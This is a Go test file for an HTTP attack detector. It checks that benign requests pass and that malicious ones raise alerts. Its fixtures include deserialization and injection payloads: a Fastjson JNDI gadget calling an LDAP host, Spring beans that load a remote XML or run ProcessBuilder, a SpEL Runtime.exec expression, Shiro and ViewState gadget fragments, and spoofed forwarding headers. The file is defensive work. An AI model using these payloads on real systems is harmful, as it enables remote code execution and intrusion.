//go:build minirehs_regions

package secvec

import (
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"strconv"
	"strings"
	"testing"
)

func TestDestinationAuthorityIsNotAProxyIdentity(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()
	for _, host := range []string{"localhost", "localhost:8080", "LOCALHOST", "localhost.example", "shop.test:8080"} {
		for _, target := range []string{"/catalog", "http://" + host + "/catalog"} {
			raw := []byte("GET " + target + " HTTP/1.1\r\nHost: " + host + "\r\n\r\n")
			r, err := d.DetectInto(raw, cfg, nil, &w)
			if err != nil || r.Alert || r.Review || r.Incomplete || r.Regions.Stats.TrustHeaders != 0 {
				t.Fatalf("%s %s: %v, alert=%v review=%v trust=%d", host, target, err, r.Alert, r.Review, r.Regions.Stats.TrustHeaders)
			}
		}
	}
	var s httpWireIntegrityState
	s.inspectHostHeader([]byte("shop.test"), false)
	if !s.inspectHostHeader([]byte("localhost"), false) || s.trust&HTTPTrustHostAuthorityConflict == 0 {
		t.Error("lost conflicting authority evidence")
	}
	if _, bad := s.inspectAuthority([]byte("localhost"), true); !bad {
		t.Error("lost proxy override evidence")
	}
}

func TestTokenEvidenceAndWireTrustAreIndependent(t *testing.T) {
	if HTTPBehavior(clsBehAuthTamper) != HTTPBehaviorAuthTamper || HTTPBehaviorAuthTamper == HTTPBehaviorTrustHeaderPoison {
		t.Fatal("token and wire trust evidence share an ordinal")
	}
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()
	header := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"RS256","jku":"https://keys.example.test/keys.json"}`))
	claims := base64.RawURLEncoding.EncodeToString([]byte(`{"iss":"https://keys.example.test/"}`))
	raw := []byte("GET /catalog HTTP/1.1\r\nHost: shop.test\r\nAuthorization: Bearer " + header + "." + claims + ".example\r\n\r\n")
	r, err := d.DetectInto(raw, cfg, nil, &w)
	if err != nil || r.Alert || r.Review || r.Regions.Stats.JWT != JWTRemoteKey || r.Regions.Stats.TrustHeaders != 0 {
		t.Fatalf("reference: err=%v, alert=%t, review=%t, flags=%d", err, r.Alert, r.Review, r.Regions.Stats.JWT)
	}
	r, err = d.DetectInto([]byte("GET / HTTP/1.1\r\nHost: shop.test\r\n\r\n"), cfg, nil, &w)
	if err != nil || r.Regions.Stats.JWT != 0 || r.Evidence.Kind != 0 {
		t.Fatal("workspace retained previous evidence")
	}
}

func TestRPCResourceAndAliasScope(t *testing.T) {
	if !rpcResourceName("//catalog.service.test/products/abc-123") {
		t.Fatal("resource name")
	}
	for _, s := range []string{"//127.0.0.1/products/123", "//localhost/items/123", "//user@catalog.service.test/items/123", "//catalog.service.test/a/../b", "//catalog.service.test/a?next=b"} {
		if rpcResourceName(s) {
			t.Errorf("ambiguous resource %q", s)
		}
	}
	var b httpParamBatch
	var doc strings.Builder
	doc.WriteString("query {")
	for i := 0; i < 24; i++ {
		fmt.Fprintf(&doc, " item%d: statistic%d ", i, i)
	}
	doc.WriteString("}")
	b.dissectGraphQLDocument([]byte(doc.String()), false, 0)
	if b.stats.GraphQLFlags&HTTPGraphQLManyAliases == 0 || b.stats.GraphQLFlags&HTTPGraphQLAliasAmplification != 0 {
		t.Errorf("unrelated fields treated as repeated calls, flags %d", b.stats.GraphQLFlags)
	}
}

func TestSentinelDoesNotCertifyFullInspection(t *testing.T) {
	var b httpParamBatch
	b.stats.OmittedFields = 1
	b.stats.mark(HTTPPayloadLimit)
	b.sweepOmittedSentinel([]byte(`<!doctype html><html><img src="catalog.png"></html>`))
	if b.stats.PaddingBypassHits != 0 || !b.stats.SentinelSwept() || b.stats.VerifiedBusinessRead() || !b.stats.Incomplete {
		t.Fatalf("unexpected coverage: %+v", b.stats)
	}
	b.stats.SentinelCapped = true
	if b.stats.SentinelSwept() || b.stats.VerifiedBusinessRead() {
		t.Fatal("capped tail recorded as complete")
	}
}

func TestSerializedAndProtocolContextRegressions(t *testing.T) {
	m, err := DefaultPayloadModel()
	if err != nil {
		t.Fatal(err)
	}
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	var w HTTPRegionWorkspace
	defer w.Close()

	// 1. W3C JSON-LD @context schema.org vs Fastjson gadget @type
	jsonLD := []byte(`{"@context":"https://schema.org","@type":"SoftwareApplication","name":"org.apache.commons.text"}`)
	if rLD, err := m.DetectPayload(jsonLD); err != nil || rLD.Alert || rLD.Review {
		t.Fatalf("json-ld: err=%v alert=%v review=%v", err, rLD.Alert, rLD.Review)
	}
	fj := []byte(`{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://198.51.100.10:1389/Exploit","autoCommit":true}`)
	if rFJ, err := m.DetectPayload(fj); err != nil || !rFJ.Alert || rFJ.Family != ClassDeserialization {
		t.Fatalf("fastjson: err=%v alert=%v family=%q", err, rFJ.Alert, rFJ.Family)
	}

	// 2. Istio/Envoy post-public sidecar loopback hops vs spoofed loopback before public hop
	meshReq := []byte("POST /federation/graphql HTTP/1.1\r\nHost: shop.test\r\nX-Forwarded-For: 154.192.1.33, 127.0.0.1, 10.244.66.147, 127.0.0.6\r\nContent-Type: application/json\r\nContent-Length: 2\r\n\r\n{}")
	if rMesh, err := d.DetectInto(meshReq, cfg, nil, &w); err != nil || rMesh.Alert || rMesh.Review {
		t.Fatalf("mesh XFF: err=%v alert=%v review=%v", err, rMesh.Alert, rMesh.Review)
	}
	spoofReq := []byte("GET /admin HTTP/1.1\r\nHost: shop.test\r\nX-Forwarded-For: 127.0.0.1, 198.51.100.7\r\n\r\n")
	if rSpoof, err := d.DetectInto(spoofReq, cfg, nil, &w); err != nil || !rSpoof.Alert || rSpoof.Regions.Stats.TrustHeaders == 0 {
		t.Fatalf("spoofed XFF: err=%v alert=%v trust=%d", err, rSpoof.Alert, rSpoof.Regions.Stats.TrustHeaders)
	}

	// 3. GraphQL circular nesting DoS vs nested UI property aliases & uppercase URL macro
	var b httpParamBatch
	circ := "query CircularDoS { wf { owner { org { members { wf { owner { org { members { wf { owner { org { members { wf { owner { org { members { id } } } } } } } } } } } } } } } }"
	b.dissectGraphQLDocument([]byte(circ), false, 0)
	if b.stats.GraphQLFlags&HTTPGraphQLDepthExcess == 0 {
		t.Fatalf("expected circular GraphQL depth excess flag, got %#x", b.stats.GraphQLFlags)
	}
	macroReq := []byte("GET /getuid?url=%2F%2Fx.bidswitch.net%2Fsync%3Fdsp_id%3D59%26user_id%3D%7B%7BUUID%7D%7D HTTP/1.1\r\nHost: sync.test\r\n\r\n")
	if rMacro, err := d.DetectInto(macroReq, cfg, nil, &w); err != nil || rMacro.Alert || rMacro.Review {
		t.Fatalf("uppercase URL macro: err=%v alert=%v review=%v", err, rMacro.Alert, rMacro.Review)
	}
	if hasOnlyUppercaseURLMacros("//x.example.com/sync?u={{config}}") {
		t.Fatal("lowercase SSTI expression accepted as uppercase URL macro")
	}

	// 4. Node-scoped Spring <bean> XML config (including all 6 xml-controls + XML comment isolation) vs dangerous Spring XML gadgets
	benignSpringXMLControls := map[string]string{
		"stat_advisor":        `<bean id="statAdvisor-1" class="com.alibaba.druid.support.spring.stat.annotation.StatAnnotationAdvisor"><property name="druidStatInterceptor" value="dubboStat"/><property name="pointcut" value="execution(* app.service..*(..))"/></bean>`,
		"property":            `<bean id="greeting" class="com.example.app.Greeting"><property name="title" value="Blue"/></bean>`,
		"ctor":                `<bean id="greeting" class="com.example.app.Greeting"><constructor-arg value="Blue"/></bean>`,
		"java-string-ctor":    `<bean id="title" class="java.lang.String"><constructor-arg value="Blue"/></bean>`,
		"factory-method":      `<bean id="utc" class="java.time.Clock" factory-method="systemUTC"/>`,
		"comment":             `<bean id="greeting" class="com.example.app.Greeting"><property name="title" value="Blue"/></bean><!-- factory-method="systemUTC" -->`,
		"separate-element":    `<beans><bean id="greeting" class="com.example.app.Greeting"/><bean id="utc" factory-bean="clockFactory" factory-method="systemUTC"/></beans>`,
		"commented-bean-node": `<beans><bean id="greeting" class="com.example.app.Greeting"/><!-- <bean id="legacy" class="com.example.app.LegacyClock" factory-method="systemUTC"><constructor-arg value="UTC"/></bean> --></beans>`,
	}
	for name, xmlDoc := range benignSpringXMLControls {
		if rBean, err := m.DetectPayload([]byte(xmlDoc)); err != nil || rBean.Alert || rBean.Review || rBean.HasSerializedContent() {
			t.Fatalf("benign Spring XML %s (payload): err=%v alert=%v review=%v ser=%#x", name, err, rBean.Alert, rBean.Review, rBean.SerializedContent)
		}
		xmlReq := []byte("POST /spring/beans HTTP/1.1\r\nHost: app.test\r\nContent-Type: application/xml\r\nContent-Length: " +
			strconv.Itoa(len(xmlDoc)) + "\r\n\r\n" + xmlDoc)
		if rHTTP, err := d.DetectInto(xmlReq, cfg, nil, &w); err != nil || rHTTP.Alert || rHTTP.Review {
			t.Fatalf("benign Spring XML %s (http): err=%v alert=%v review=%v kind=%v", name, err, rHTTP.Alert, rHTTP.Review, rHTTP.Evidence.Kind)
		}
	}
	for name, evilXML := range map[string]string{
		"druid_datasource": `<bean id="ds" class="com.alibaba.druid.pool.DruidDataSource"><property name="initSql" value="SELECT 1"/></bean>`,
		"process_builder":  `<bean id="pb" class="java.lang.ProcessBuilder"><constructor-arg><list><value>id</value></list></constructor-arg></bean>`,
		"nested_app_ctx":   `<beans><!-- comment --><bean id="ctx" class="org.springframework.context.support.ClassPathXmlApplicationContext"><constructor-arg value="http://198.51.100.9/poc.xml"/></bean></beans>`,
		"active_spel":      `<bean id="g" class="com.example.app.Greeting"><property name="title" value="#{T(java.lang.Runtime).getRuntime().exec('id')}"/></bean>`,
	} {
		if rEvil, err := m.DetectPayload([]byte(evilXML)); err != nil || !rEvil.Alert ||
			(rEvil.Family != ClassDeserialization && !(name == "active_spel" && rEvil.Family == ClassSSTI)) {
			t.Fatalf("dangerous Spring XML %s (payload): err=%v alert=%v family=%q", name, err, rEvil.Alert, rEvil.Family)
		}
		evilReq := []byte("POST /spring/beans HTTP/1.1\r\nHost: app.test\r\nContent-Type: application/xml\r\nContent-Length: " +
			strconv.Itoa(len(evilXML)) + "\r\n\r\n" + evilXML)
		if rEvilHTTP, err := d.DetectInto(evilReq, cfg, nil, &w); err != nil || !rEvilHTTP.Alert {
			t.Fatalf("dangerous Spring XML %s (http): err=%v alert=%v", name, err, rEvilHTTP.Alert)
		}
	}

	// 4b. Five-state Java native serialization: truncated / outer-wrapped rO0AB MUST NOT set benignSerialized, whereas complete LinkedHashMap is verified benign
	for name, truncReq := range map[string]string{
		"xstream_wrapped_truncated_pq": "POST /xml HTTP/1.1\r\nHost: app.test\r\nContent-Type: application/xml\r\nContent-Length: 196\r\n\r\n" +
			"<java.util.PriorityQueue serialization='custom'><com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data><buf>rO0ABXNyABpqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZQ==</buf></com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data></java.util.PriorityQueue>",
		"shiro_wrapped_truncated_hash": "GET /admin HTTP/1.1\r\nHost: app.test\r\nCookie: rememberMe=deleteMe; rememberMe=base64(rO0ABXNyABNvcmcuYXBhY2hlLnNoaXJvLmNyeXB0by5BYnN0cmFjdEhhc2g=)\r\n\r\n",
		"shiro_ellipsis_truncated":     "GET /admin HTTP/1.1\r\nHost: app.test\r\nCookie: rememberMe=rO0ABXNyABdvcmcuYXBhY2hlLnNoaXJvLnN1YmplY3QuU2ltcGxlU3ViamVjdA...\r\n\r\n",
	} {
		rTrunc, err := d.DetectInto([]byte(truncReq), cfg, nil, &w)
		if err != nil || !rTrunc.Alert || rTrunc.Regions.Stats.SerializedContent&SerializedJavaNative == 0 {
			t.Fatalf("%s: expected Alert=true with SerializedJavaNative, got err=%v alert=%v review=%v ser=%#x",
				name, err, rTrunc.Alert, rTrunc.Review, rTrunc.Regions.Stats.SerializedContent)
		}
	}
	completeMapBytes, err := hex.DecodeString("aced0005737200176a6176612e7574696c2e4c696e6b6564486173684d617034c04e5c106cc0fb0200015a000b6163636573734f72646572787200116a6176612e7574696c2e486173684d61700507dac1c31660d103000246000a6c6f6164466163746f724900097468726573686f6c6478703f4000000000000c770800000010000000017400016b740001767800")
	if err != nil {
		t.Fatal(err)
	}
	if st := validateJavaNativeStream(completeMapBytes); st != serialStateVerifiedBenign {
		t.Fatalf("expected serialStateVerifiedBenign on complete LinkedHashMap, got %d", st)
	}
	mapB64 := base64.StdEncoding.EncodeToString(completeMapBytes)
	if rMap, err := m.DetectPayload([]byte(mapB64)); err != nil || rMap.Alert || rMap.Review || !rMap.HasSerializedContent() {
		t.Fatalf("complete LinkedHashMap payload: err=%v alert=%v review=%v ser=%#x", err, rMap.Alert, rMap.Review, rMap.SerializedContent)
	}

	// 5. URL-encoded %22/wEP...%3D .NET ViewState gadget detection
	vsPayload := base64.StdEncoding.EncodeToString([]byte("\xff\x01\x0f\x0fSystem.Configuration.Install.AssemblyInstaller,calc.exe"))
	vsReq := []byte("POST /app/view HTTP/1.1\r\nHost: app.test\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " +
		strconv.Itoa(len("v=ObjectStateFormatter+payload%3D%22")+len(vsPayload)+len("%3D%22")) +
		"\r\n\r\nv=ObjectStateFormatter+payload%3D%22" + vsPayload + "%3D%22")
	if rVS, err := d.DetectInto(vsReq, cfg, nil, &w); err != nil || !rVS.Alert || rVS.Evidence.Kind != HTTPBehaviorDeserialization {
		t.Fatalf("URL-encoded ViewState gadget: err=%v alert=%v kind=%v", err, rVS.Alert, rVS.Evidence.Kind)
	}

	// 6. ReconstructedHTTPConfig reserve admission on >128 KiB stale Content-Encoding plaintext JSON vs strict Wire gap
	recCfg, err := ReconstructedHTTPConfig(1, 4<<20)
	if err != nil {
		t.Fatal(err)
	}
	var bigJSON strings.Builder
	bigJSON.WriteString(`{"version":"1.0","items":[`)
	for i := 0; i < 2400; i++ {
		if i > 0 {
			bigJSON.WriteByte(',')
		}
		bigJSON.WriteString(`{"id":"item-00000000-1111-2222-3333-444444444444","status":"ok"}`)
	}
	bigJSON.WriteString(`]}`)
	staleBody := bigJSON.String()
	staleReq := []byte("POST /telemetry HTTP/1.1\r\nHost: api.test\r\nContent-Encoding: gzip\r\nContent-Type: application/json\r\nContent-Length: " +
		strconv.Itoa(len(staleBody)) + "\r\n\r\n" + staleBody)
	var wWire, wRec HTTPRegionWorkspace
	defer wWire.Close()
	defer wRec.Close()
	wWire.SetFramingOptions(HTTPFramingOptions{WireMessage: true})
	if rWire, _, err := d.ShadowInto(staleReq, cfg, nil, &wWire, HTTPShadowOptions{Input: HTTPInputComplete}); err != nil || !rWire.Incomplete || rWire.Regions.CoverageIssues()&HTTPContentCoding == 0 {
		t.Fatalf("wire must remain incomplete on stale Content-Encoding: err=%v inc=%v issues=%#x", err, rWire.Incomplete, rWire.Regions.CoverageIssues())
	}
	wRec.SetFramingOptions(recCfg.Framing)
	if err := wRec.SetByteBudget(recCfg.Budget); err != nil {
		t.Fatal(err)
	}
	if rRec, sRec, err := recCfg.Detector.ShadowInto(staleReq, recCfg.Multi, nil, &wRec, HTTPShadowOptions{Input: HTTPInputComplete}); err != nil || rRec.Incomplete || rRec.Alert || rRec.Review || !rRec.Regions.VerifiedBusinessRead() || sRec.Action != HTTPObserve {
		t.Fatalf("reconstructed >128KiB stale coding JSON: err=%v inc=%v alert=%v rev=%v action=%v issues=%#x", err, rRec.Incomplete, rRec.Alert, rRec.Review, sRec.Action, rRec.Regions.CoverageIssues())
	}
}

func TestSentinelBlockActiveStarts(t *testing.T) {
	var buf [9]byte
	for pair := 0; pair < 65536; pair++ {
		i := pair & 7
		buf[i], buf[i+1] = byte(pair>>8), byte(pair)
		var want uint8
		for j, c := range buf[:8] {
			if sentinelSecondLUT[c]&(uint64(1)<<(buf[j+1]&63)) != 0 {
				want |= 1 << j
			}
		}
		if got := sentinelBlock(buf[:]); got != want {
			t.Fatalf("input %x: starts %08b, want %08b", buf, got, want)
		}
	}
}

func TestSentinelDecodeOrderAcrossBlocks(t *testing.T) {
	for pad := 0; pad < 97; pad++ {
		for _, tc := range []struct {
			text    string
			hit     bool
			decodes int
			capped  bool
		}{
			{"gASV!rO0AB", true, 32, false},
			{"rO0AB!gASV", true, 31, false},
			{"gASV!gASV", false, 32, true},
			{"gASV!gAS", false, 32, false},
			{"gASV!gASV!rO0AB", true, 32, true},
		} {
			s := HTTPScanStats{SentinelDecodes: 31}
			text := strings.Repeat("a", pad) + tc.text
			if pad >= 17 {
				text += strings.Repeat("!", 76)
			}
			hit := hasSentinelAttackAnchor([]byte(text), &s)
			if hit != tc.hit || int(s.SentinelDecodes) != tc.decodes || s.SentinelCapped != tc.capped {
				t.Errorf("pad=%d case=%+v got hit=%t decodes=%d capped=%t", pad, tc, hit, s.SentinelDecodes, s.SentinelCapped)
			}
		}
	}
}

func TestSentinelWindowAlphabet(t *testing.T) {
	// Every relevant bit, including upper case, NUL, and binary neighbours.
	var buf [64]byte
	for b := 0; b < 256; b++ {
		for n := 1; n <= len(buf); n++ {
			buf[n-1] = byte(b)
			p, f := sentinelWindowFlags(buf[:n])
			var wantP, wantF uint64
			if b >= 32 && b < 64 {
				wantP = uint64(1) << b
			}
			if b >= 64 && b < 128 {
				wantF = uint64(1) << ((b | 32) - 64)
			}
			if p != wantP || f != wantF {
				t.Fatalf("byte %d length %d masks %x/%x want %x/%x", b, n, p, f, wantP, wantF)
			}
		}
	}
}
